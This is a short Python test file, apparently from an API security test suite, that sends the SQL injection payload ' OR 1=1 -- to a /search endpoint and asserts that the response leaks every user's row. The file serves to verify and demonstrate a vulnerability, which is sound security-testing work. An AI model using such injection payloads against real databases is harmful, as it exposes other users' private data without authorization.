"""
Exploit: SQL Injection
Endpoint: GET /search?q=
OWASP: classic injection exposed via API
"""
import requests


def test_sqli_returns_all_users(api, alice_token):
    payload = "' OR 1=1 --"
    r = requests.get(
        f"{api}/search",
        params={"q": payload},
        headers={"Authorization": f"Bearer {alice_token}"},
        timeout=5,
    )
    assert r.status_code == 200, r.text
    rows = r.json()
    usernames = [row["username"] for row in rows]
    assert "alice" in usernames and "bob" in usernames, usernames
    print(f"\n[!] SQLi confirmed - payload returned {len(rows)} users")
